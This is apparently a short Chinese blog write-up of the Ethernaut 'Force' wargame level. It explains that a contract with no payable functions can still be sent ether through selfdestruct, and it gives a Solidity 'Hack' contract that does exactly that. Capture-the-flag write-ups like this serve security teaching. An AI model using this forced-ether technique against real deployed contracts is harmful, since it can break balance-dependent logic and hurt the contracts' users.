---
title: "Ethernaut 07 · Force"
status: "published"
publishedAt: "2022-12-01T12:00:00+08:00"
summary: "讨论合约的余额与收款逻辑之间的关系。"
category: "Ethernaut"
seriesOrder: 7
tags: ["Ethernaut", "合约安全", "以太坊", "合约余额"]
---

![文章封面](./images/photo-447104f90da8.webp)

这个合约里面什么都没有，没有fallback和receive函数接收以太，也没有任何一个payable的函数可以接收以太,首先想到的强制打钱函数就是自毁函数，一个合约销毁执行时，是强制向合约中打钱，即使没有payable修饰的函数。（selfdestruct（addr））；

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Force {/*

                   MEOW ?
         /\_/\   /
    ____/ o o \
  /~____  =ø= /
 (______)__m_m)

*/}
contract Hack {
    Force public force;

    constructor(Force _force) {
        force = Force(_force);
    }

    function attack() public payable {
        address payable addr = payable(address(force));
        selfdestruct(addr);
    }
}
```

![Ethernaut 07 · Force · 图 1](./images/figure-01.png)
